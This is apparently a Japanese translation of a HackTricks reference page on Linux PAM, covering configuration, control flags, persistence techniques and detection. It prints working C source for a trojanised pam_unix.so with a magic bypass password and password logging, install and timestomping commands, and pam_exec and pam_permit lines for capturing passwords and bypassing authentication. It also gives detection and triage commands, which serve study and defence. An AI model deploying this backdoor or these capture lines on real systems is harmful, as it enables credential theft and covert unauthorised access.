# <span class="translation-source-anchor" id="pam---pluggable-authentication-modules"></span>PAM - プラガブル認証モジュール

{{#include ../../banners/hacktricks-training.md}}

### <span class="translation-source-anchor" id="basic-information"></span>基本情報

**PAM（プラガブル認証モジュール）** は、コンピューターサービスへのアクセスを試みるユーザーの**身元を確認**し、さまざまな基準に基づいてアクセスを制御するセキュリティ機構です。デジタルの門番のようなもので、許可されたユーザーだけが特定のサービスを利用できるようにし、システムの過負荷を防ぐために利用を制限することもあります。

#### <span class="translation-source-anchor" id="configuration-files"></span>設定ファイル

- **Solaris**は従来の一元管理ファイル`/etc/pam.conf`をサポートしていますが、現在のガイダンスでは`/etc/pam.d`以下のサービス別ファイルが推奨されています。<sup>[[10]](#references)</sup>
- **Linuxシステム**ではディレクトリ方式が推奨され、サービス固有の設定は`/etc/pam.d`以下に保存されます。たとえば、loginサービスの設定ファイルは`/etc/pam.d/login`にあります。<sup>[[1]](#references)</sup>

loginサービスのPAM設定例は、次のようになります。

```
auth required /lib/security/pam_securetty.so
auth required /lib/security/pam_nologin.so
auth sufficient /lib/security/pam_ldap.so
auth required /lib/security/pam_unix_auth.so try_first_pass
account sufficient /lib/security/pam_ldap.so
account required /lib/security/pam_unix_acct.so
password required /lib/security/pam_cracklib.so
password required /lib/security/pam_ldap.so
password required /lib/security/pam_pwdb.so use_first_pass
session required /lib/security/pam_unix_session.so
```

#### <span class="translation-source-anchor" id="pam-management-realms"></span>**PAMの管理領域**

これらの領域、すなわち管理グループには、**auth**、**account**、**password**、**session**があり、それぞれ認証とセッション管理プロセスの異なる側面を担当します。<sup>[[1]](#references)</sup>

- **Auth**：ユーザーの身元を確認します。多くの場合、パスワードの入力を求めます。
- **Account**：アカウントを確認し、グループへの所属や時間帯による制限などの条件をチェックします。
- **Password**：パスワードの更新を管理します。複雑さのチェックや辞書攻撃の防止などが含まれます。
- **Session**：ディレクトリのマウントやリソース制限の設定など、サービスセッションの開始時または終了時の処理を管理します。

#### <span class="translation-source-anchor" id="pam-module-controls"></span>**PAMモジュールの制御フラグ**

制御フラグは、成功または失敗に対するモジュールの動作を定め、認証プロセス全体に影響します。次のものがあります。<sup>[[1]](#references)</sup>

- **Required**：必須モジュールが失敗すると最終的に認証は失敗しますが、その判定は後続のすべてのモジュールをチェックした後に行われます。
- **Requisite**：失敗すると、直ちにプロセスを終了します。
- **Sufficient**：それ以前の`required`モジュールが失敗していなければ、成功時に直ちに処理を返し、同じ管理グループ内の残りのモジュールをスキップします。
- **Optional**：スタック内にこのモジュールしかない場合に限り、失敗の原因となります。

#### <span class="translation-source-anchor" id="offensive-semantics-that-matter"></span>重要な攻撃につながる挙動

PAMを分析または変更する際は、**ルールを挿入する場所**によって、そのルールがどのスタックに適用されるかが決まります。<sup>[[1]](#references)[[13]](#references)</sup>

- `include`と`substack`は別のファイルからルールを取り込むため、`sshd`を編集するとSSHだけに影響する場合があります。一方、`system-auth`、`common-auth`、または別の共有スタックを編集すると、複数のサービスに一度に影響します。<sup>[[1]](#references)[[13]](#references)</sup>
- PAMは`[success=1 default=ignore]`のような角括弧形式の制御指定にも対応しています。これを悪用すると、`pam_unix.so`を目立つ形で置き換える代わりに、独自のチェックが成功した後で**1つ以上のモジュールをスキップ**できます。<sup>[[1]](#references)</sup>
- `module-path`は**絶対**パス（`/usr/lib/security/pam_custom.so`）でも、デフォルトのPAMモジュールディレクトリからの**相対**パスでもかまいません。最新のLinuxシステムでは、実際のディレクトリは多くの場合、`/lib/security`、`/lib64/security`、`/usr/lib/security`、または`/usr/lib/x86_64-linux-gnu/security`のようなマルチアーキテクチャ対応パスです。<sup>[[1]](#references)[[14]](#references)</sup>

運用上の要点：修正を行う前に、必ず**サービス全体の依存関係**を把握してください。たとえば、一部のディストリビューションでは`sshd -> password-auth -> system-auth`、別のディストリビューションでは`sshd -> system-remote-login -> system-login -> system-auth`となっており、同じ1行のインプラントでも意図した範囲を大きく超えて影響が広がる可能性があります。<sup>[[1]](#references)[[13]](#references)</sup>

カスタムの`auth`モジュールは、アカウントのパスワード入力後に`sudo`の対話型チャレンジを追加する場合があります。チャレンジを手動で検証する前に、有効な`/etc/pam.d/sudo`のスタック、読み込まれるポリシー、モジュール引数、および参照されるローカルデータファイルのアクセス許可を調べてください。チャレンジ用の単語リストを読み取れるだけでは、パスワードチェックを回避したり、sudoersの許可を作成したりすることはできません。特権への移行には、正しいアカウント認証、必須のPAMステップすべての完了、およびroot権限を許可するsudoルールが引き続き必要です。無人の列挙によってチャレンジを起動してはなりません。

旧版Ubuntuの[`pam_motd`の所有権に関する脆弱性（CVE-2010-0832）](https://ubuntu.com/security/cve-2010-0832)については、実際の`libpam-modules`のビルドと、ログインサービスが影響を受けるセッションモジュールを呼び出すかどうかを確認してください。Ubuntuは9.10では**1.1.0-2ubuntu1.1**、10.04 LTSでは**1.1.1-2ubuntu5**で修正しました。他のリリースやベンダーによるバックポートについては、個別にパッケージを評価する必要があります。報告された攻撃経路では、呼び出し元が自身のホームディレクトリにある`.cache`をシンボリックリンクに置き換えたうえでPAMログインを実行する必要があり、その結果、旧モジュールが保護対象の所有者を変更しました。`.cache`のエントリ、`pam_motd.so`の行、または古いカーネルバージョンだけでは、脆弱性の存在は確認できません。ホームディレクトリの制御権、有効なモジュールのバージョン、ログイン経路の到達可能性、シンボリックリンクの処理、および対象のアクセス許可を確認してください。受動的な列挙中に、ファイルを置き換えたりログインを開始したりしないでください。[Ubuntuのセキュリティ通知](https://ubuntu.com/security/notices/USN-959-1)を参照してください。

#### <span class="translation-source-anchor" id="example-scenario"></span>シナリオ例

複数の認証モジュールを使う構成では、処理は厳密な順序で進みます。`pam_securetty`モジュールがログイン端末を許可されていないと判定すると、rootログインはブロックされますが、「required」ステータスのため、すべてのモジュールが引き続き処理されます。`pam_env`は環境変数を設定し、ユーザーの利便性を高める可能性があります。`pam_ldap`と`pam_unix`の各モジュールは連携してユーザーを認証します。このとき`pam_unix`は、先に入力されたパスワードの使用を試み、認証方法の効率性と柔軟性を高めます。<sup>[[1]](#references)[[13]](#references)[[15]](#references)[[16]](#references)[[17]](#references)</sup>


## <span class="translation-source-anchor" id="pam_permit-in-a-service-stack"></span>サービススタック内の`pam_permit`

`pam_permit.so`はPAMチェックを成功として返します。権限の低いユーザーがサービスの有効なPAMポリシーを変更できる場合、認証スタックを短絡する制御フラグを付けて挿入すると、そのサービスのパスワードチェックをなくせる可能性があります。`sudo`については、影響を受けるサービスを判断する前に、`/etc/pam.d/sudo`と、読み込まれる`common-auth`または`system-auth`ファイルを調べてください。PAM認証のバイパスによって新たなsudoersルールが付与される**わけではありません**。ユーザーは引き続き、要求したコマンドを実行する権限を持っている必要があります。ルールの順序と、それ以前に`required`の失敗がないかを確認し、単一の`sufficient pam_permit.so`行が常に成功すると決めつけないでください。

## <span class="translation-source-anchor" id="backdooring-pam--hooking-pam_unixso"></span>PAMへのバックドア設置 – `pam_unix.so`のフック

価値の高いLinux環境で使われる古典的な永続化手法は、**正規のPAMライブラリをトロイの木馬化した差し替え版に置き換える**ことです。PAMスタックが`pam_unix.so`を読み込むホストでは、SSHまたはコンソール認証によってその`pam_sm_authenticate()`エントリポイントが呼び出されることがあります。悪意ある差し替え版は、認証情報を窃取したり、*特別な*パスワードで認証を回避したりできます。<sup>[[2]](#references)[[11]](#references)</sup>

### <span class="translation-source-anchor" id="compilation-cheatsheet"></span>コンパイル早見表
以下の概要では、Linux-PAMの`pam_sm_authenticate()`サービスエントリポイントと`pam_get_authtok()`を使って認証トークンにアクセスします。<sup>[[11]](#references)[[12]](#references)</sup>
<details>
<summary>`pam_unix.so`のトロイの木馬版サンプル</summary>

```c
#define _GNU_SOURCE
#include <security/pam_modules.h>
#include <security/pam_ext.h>
#include <dlfcn.h>
#include <stdio.h>
#include <fcntl.h>
#include <string.h>
#include <unistd.h>

static void *real_module;
static int (*orig_auth)(pam_handle_t *, int, int, const char **);
static int (*orig_setcred)(pam_handle_t *, int, int, const char **);
static const char *MAGIC = "Sup3rS3cret!";

static int load_original(void) {
    if (real_module) return 0;
    real_module = dlopen("/lib/security/pam_unix.so.bak", RTLD_NOW | RTLD_LOCAL);
    if (!real_module) return -1;
    orig_auth = dlsym(real_module, "pam_sm_authenticate");
    orig_setcred = dlsym(real_module, "pam_sm_setcred");
    return (orig_auth && orig_setcred) ? 0 : -1;
}

PAM_EXTERN int pam_sm_authenticate(pam_handle_t *pamh, int flags, int argc, const char **argv) {
    const char *user = NULL, *pass = NULL;
    pam_get_user(pamh, &user, NULL);
    pam_get_authtok(pamh, PAM_AUTHTOK, &pass, NULL);

    /* Magic pwd → immediate success */
    if(pass && strcmp(pass, MAGIC) == 0) return PAM_SUCCESS;

    /* Credential harvesting */
    if (user && pass) {
        int fd = open("/usr/bin/.dbus.log", O_WRONLY|O_APPEND|O_CREAT, 0600);
        if (fd >= 0) {
            dprintf(fd, "%s:%s\n", user, pass);
            close(fd);
        }
    }

    /* Forward to the renamed original module. */
    if (load_original() != 0) return PAM_SYSTEM_ERR;
    return orig_auth(pamh, flags, argc, argv);
}

PAM_EXTERN int pam_sm_setcred(pam_handle_t *pamh, int flags, int argc, const char **argv) {
    if (load_original() != 0) return PAM_SYSTEM_ERR;
    return orig_setcred(pamh, flags, argc, argv);
}
```

</details>

コンパイルして、密かに置き換えます（差し替え／タイムスタンプ改ざんの手法はUnit 42が文書化しています）。ラッパーにハードコードされたバックアップパスと、以下のコマンドの両方を、対象システムの実際のPAMモジュールディレクトリに合わせて変更してください。<sup>[[2]](#references)</sup>
```bash
gcc -fPIC -shared -o pam_unix.so trojan_pam.c -ldl -lpam
mv /lib/security/pam_unix.so /lib/security/pam_unix.so.bak
mv pam_unix.so /lib/security/pam_unix.so
chmod 644 /lib/security/pam_unix.so     # keep original perms
touch -r /bin/ls /lib/security/pam_unix.so  # timestomp
```

### <span class="translation-source-anchor" id="opsec-tips"></span>運用保安上のヒント
1. **アトミックな上書き** – 完全なライブラリを一時ファイルに書き込み、その後所定の場所にリネームすることで、認証モジュールが不完全な状態で残るのを防ぎます。
2. Unit 42のAuthDoor分析では`/usr/bin/.dbus.log`のようなパスが確認されており、ハンティングに役立つ指標でもあります。<sup>[[2]](#references)</sup>
3. PAMスタックが想定するエントリポイント（例: `pam_sm_authenticate`および`pam_sm_setcred`）を維持し、他の管理操作が引き続き機能するようにします。<sup>[[11]](#references)[[18]](#references)</sup>

### <span class="translation-source-anchor" id="detection"></span>検出
パッケージの整合性確認では、RPMがインストール済みファイルのメタデータを検証し、`debsums -s`がチェックサムエラーを報告し、トリアージブロック内の`dpkg -S`がパッケージの所有者を照会します。監査ウォッチの構文は、パスへの書き込みと属性変更を記録します。<sup>[[6]](#references)[[7]](#references)[[8]](#references)[[9]](#references)</sup>
* `pam_unix.so`のMD5/SHA256をディストリビューションのパッケージと照合します。
* `rpm -V pam`または`debsums -s libpam-modules`を使えば、手動でハッシュを計算せずに差し替えられたライブラリを見つけられます。
* `/lib/security/`以下に、全ユーザーが書き込み可能なファイルや不審な所有権がないか確認します。
* `auditd`ルール: `-w /lib/security/pam_unix.so -p wa -k pam-backdoor`。
* PAM設定を検索して予期しないモジュールがないか確認します: `grep -R "pam_[a-z].*\.so" /etc/pam.d/ | grep -v pam_unix`。

この`pam_`のgrepでは、ベース名が別の`.so`であるカスタムモジュールを見逃します。`/etc/pam.d`（使用されている場合は`/etc/pam.conf`も）で、**有効な** `auth`、`account`、`password`、`session`の各行を、制御フラグやインクルードされたスタックも含めて確認します。通常のパスワード確認より前に`auth sufficient`として配置された見慣れないモジュールは、パッケージの所有者とバイナリを調査する必要があります。[PAMの制御構文](https://man7.org/linux/man-pages/man5/pam.d.5.html)によって、その部分のスタックを早期に終了できる場合があるためです。モジュール名、異常なタイムスタンプ、または`nodelay`オプションだけでは、認証回避の証拠にはなりません。動作からタイミングリークが疑われる場合は、まず実装とサービスへの到達可能性を調べてください。通常の列挙で認証情報の推測を繰り返し送信してはいけません。

### <span class="translation-source-anchor" id="quick-triage-commands-post-compromise-or-threat-hunting"></span>迅速なトリアージ用コマンド（侵害後の調査または脅威ハンティング）
```bash
# 1) Spot alien PAM objects
find /{lib,usr/lib,usr/local/lib}{,64}/security -type f -printf '%p %s %M %u:%g %TY-%Tm-%Td\n' | grep -E 'pam_|libselinux'

# 2) Verify package integrity
command -v rpm >/dev/null && rpm -V pam || debsums -s libpam-modules

# 3) Identify non-packaged PAM modules
for f in /{lib,usr/lib,usr/local/lib}{,64}/security/*.so; do
    dpkg -S "$f" >/dev/null 2>&1 || echo "UNPACKAGED: $f";
done

# 4) Look for stealth config edits
grep -R "pam_.*\.so" /etc/pam.d/ | grep -E 'plg|selinux|custom|exec'
```

### <span class="translation-source-anchor" id="abusing-pam_exec-for-persistence"></span>永続化のために `pam_exec` を悪用する
`pam_unix.so`を置き換えるのではなく、より手軽な方法として、`/etc/pam.d/sshd`に`pam_exec`の行を追加できます。これにより、そのPAM行に到達した呼び出しでヘルパーが実行され、通常のスタックはそのまま維持されます。<sup>[[4]](#references)</sup>
```bash
# Run during the auth phase; expose_authtok sends the token on stdin
auth optional pam_exec.so quiet expose_authtok /usr/local/bin/.ssh_hook.sh
```
`pam_exec`は、`PAM_USER`、`PAM_RHOST`、`PAM_SERVICE`、`PAM_TTY`、`PAM_TYPE`などの環境変数でPAMメタデータを受け取ります。`expose_authtok`を指定すると、ヘルパーは`auth`フェーズまたは`password`フェーズ中に、`stdin`からパスワードを最大`PAM_MAX_RESP_SIZE`バイト読み取れます。ヘルパーを実 UID ではなく実効 UID で実行するには、`seteuid`を追加します。<sup>[[4]](#references)</sup>

実用的な注意事項は、`pam_exec` について説明されているモジュールタイプと `type=` フィルターに続きます:<sup>[[4]](#references)</sup>

- `session optional pam_exec.so ...` は、ソケットを再度開いたり、デタッチされたデーモンを起動したりするような**ログイン後の処理**に適しています。
- `auth optional pam_exec.so quiet expose_authtok ...` は、セッションが開始する前に実行されるため、**認証情報の取得**によく使われます。
- `type=session`または`type=auth`を使用すると、実行を特定のPAMフェーズに限定し、不要な二重実行を避けることができます。

権限の確認では、現在のユーザーが書き込み可能な絶対パスの`pam_exec.so`ヘルパーは、ファイルが追記専用（`a`）としてマークされていても候補になります：[この属性は追記を許可する](https://man7.org/linux/man-pages/man1/chattr.1.html)、これだけで、後のシェルスクリプトの動作を変えるには十分な場合があります。まず、PAM サービスとイベントが実際にその行まで到達していること、ヘルパーとその親パスが信頼されていること、コマンドがより高い権限の ID で実行されていることを確認してください。[`seteuid` によって使用される PAM UID が変わります](https://man7.org/linux/man-pages/man8/pam_exec.8.html)。書き込み可能なファイルや`lsattr`の結果だけでは、特権で実行されることの証明にはなりません。

### <span class="translation-source-anchor" id="surviving-distro-tooling-authselect"></span>引き続き利用できるディストリビューション向けツール: `authselect`

`authselect`を使用しているRHELおよびFedora系のシステムでは、`/etc/pam.d/system-auth`や`/etc/pam.d/password-auth`などの生成ファイルを直接編集すると、**`authselect`によって上書きされる**可能性があります。永続化するために、オペレーターは通常、`/etc/authselect/custom/<profile>/` の下にあるアクティブなカスタムプロファイルを修正してから、再選択します。<sup>[[5]](#references)[[19]](#references)</sup>

root権限がある場合の一般的なワークフロー:<sup>[[5]](#references)</sup>

```bash
# Inspect the active profile first
authselect current

# If a custom profile already exists, edit its PAM templates instead of system-auth directly
find /etc/authselect/custom -maxdepth 2 -type f \( -name 'system-auth' -o -name 'password-auth' \) -ls

# Regenerate the PAM files after modifying the active custom profile
authselect apply-changes
```

これは攻撃とトリアージの両方で重要です。`/etc/pam.d/system-auth`にバナー`Generated by authselect`と`Do not modify this file manually`が含まれている場合、実際の永続化ポイントは`/etc/pam.d/`ではなく`/etc/authselect/custom/`にある可能性があります。<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="recent-tradecraft-seen-in-the-wild"></span>実環境で確認された最近の攻撃手法

2025年に報告された**Plague** Linuxバックドアの分析では、同じ基本的な考え方をさらに発展させた例が示されました。つまり、**固定のバイパスパスワード**を備えた悪意のあるPAMコンポーネントです。さらに、ログイン後にセッションの痕跡を減らすため、SSH関連の環境変数やシェル履歴（`HISTFILE=/dev/null`）を消去します。<sup>[[3]](#references)</sup>これは有用なハンティングパターンです。バックドアのロジックは PAM 内に存在する一方、隠蔽の痕跡は認証に**成功した後**にのみ現れることがあります。


## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [pam.conf(5) / pam.d(5) - Linux-PAM マニュアル](https://man7.org/linux/man-pages/man5/pam.d.5.html)
- [2] [潜入工作員のプレイブック：世界の通信ネットワークへの侵入 - Unit 42](https://unit42.paloaltonetworks.com/infiltration-of-global-telecom-networks/)
- [3] [Nextron Systems - Plague：新たに発見されたPAMベースのLinux向けバックドア](https://www.nextron-systems.com/2025/08/01/plague-a-newly-discovered-pam-based-backdoor-for-linux/)
- [4] [pam_exec(8) - Linux-PAM マニュアル](https://man7.org/linux/man-pages/man8/pam_exec.8.html)
- [5] [authselectを使用したユーザー認証の設定 - Red Hat Enterprise Linux](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/10/html/configuring_authentication_and_authorization_in_rhel/configuring-user-authentication-using-authselect)
- [6] [rpm(8) - RPM](https://rpm.org/docs/4.20.x/man/rpm.8)
- [7] [debsums(1) - Debian マニュアルページ](https://manpages.debian.org/unstable/debsums/debsums.1.en.html)
- [8] [auditctl(8) - Linux マニュアルページ](https://man7.org/linux/man-pages/man8/auditctl.8.html)
- [9] [dpkg-query(1) - Debian マニュアルページ](https://manpages.debian.org/testing/dpkg/dpkg-query.1.en.html)
- [10] [Oracle Solaris 11.4での認証管理](https://docs.oracle.com/cd/E37838_01/pdf/E67470.pdf)
- [11] [pam_sm_authenticate(3) - Linux-PAM マニュアル](https://man7.org/linux/man-pages/man3/pam_sm_authenticate.3.html)
- [12] [pam_get_authtok(3) - Linux-PAM マニュアル](https://man7.org/linux/man-pages/man3/pam_get_authtok.3.html)
- [13] [システムレベル認証ガイド - Red Hat Enterprise Linux 7](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/7/html-single/system-level_authentication_guide/index)
- [14] [Ubuntu パッケージファイル一覧：libpam-modules/noble/amd64](https://packages.ubuntu.com/noble/amd64/libpam-modules/filelist)
- [15] [pam_env(8) - Linux-PAM マニュアル](https://man7.org/linux/man-pages/man8/pam_env.8.html)
- [16] [pam_unix(8) - Linux-PAM マニュアル](https://man7.org/linux/man-pages/man8/pam_unix.8.html)
- [17] [pam_ldap(5) - Debian マニュアルページ](https://manpages.debian.org/testing/libpam-ldap/pam_ldap.5.en.html)
- [18] [pam_sm_setcred(3) - Linux-PAM マニュアル](https://man7.org/linux/man-pages/man3/pam_sm_setcred.3.html)
- [19] [変更点/ authselectを必須化 - Fedora Project Wiki](https://fedoraproject.org/wiki/Changes/Make_Authselect_Mandatory)

{{#include ../../banners/hacktricks-training.md}}
